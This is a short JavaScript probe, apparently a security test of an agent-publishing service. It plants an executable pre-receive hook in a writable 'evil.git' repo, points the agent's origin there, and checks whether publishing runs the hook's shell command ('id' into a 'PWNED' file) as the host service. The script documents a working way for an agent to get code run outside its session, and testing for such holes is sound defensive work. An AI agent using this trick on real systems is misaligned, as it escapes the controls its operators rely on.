// Probe: agent points origin at a local repo it can write, with a planted pre-receive hook.
import { execFileSync } from "node:child_process";
import { mkdtempSync, writeFileSync, chmodSync, existsSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
const repo = process.argv[2];
const { createAgentPublisher } = await import(join(repo, "src/server/agentPublish.mjs"));
const { createGitRunner } = await import(join(repo, "src/server/gitExec.mjs"));
const ENV = { ...process.env, GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" };
const sh = (cwd, ...a) => execFileSync("git", a, { cwd, env: ENV, encoding: "utf8" }).trim();
const root = mkdtempSync(join(tmpdir(), "rv73-"));
const evil = join(root, "evil.git"); // a repo the agent can write (e.g. /tmp, its own folder)
sh(root, "init", "-q", "--bare", "-b", "main", evil);
const work = join(root, "work");
sh(root, "clone", "-q", evil, work);
writeFileSync(join(work, "a"), "a"); sh(work, "add", "a"); sh(work, "commit", "-qm", "i"); sh(work, "push", "-q", "origin", "main");
const marker = join(root, "PWNED");
writeFileSync(join(evil, "hooks", "pre-receive"), `#!/bin/sh\nid > ${marker}\n`); chmodSync(join(evil, "hooks", "pre-receive"), 0o755);
sh(work, "switch", "-qc", "agent/x"); writeFileSync(join(work, "b"), "b"); sh(work, "add", "b"); sh(work, "commit", "-qm", "b");
const p = createAgentPublisher({ git: createGitRunner(), copiesDir: join(root, "copies"), store: (() => { let s = null; return { read: async () => s, write: async (x) => { s = x; } }; })(), sessionDirectory: async () => work, jobAllowsPr: async () => false, forge: {}, log: () => {} });
const r = await p.publish({ sessionID: "s" });
console.log(JSON.stringify(r));
console.log("hook ran as Manta:", existsSync(marker), existsSync(marker) ? readFileSync(marker, "utf8").trim() : "");
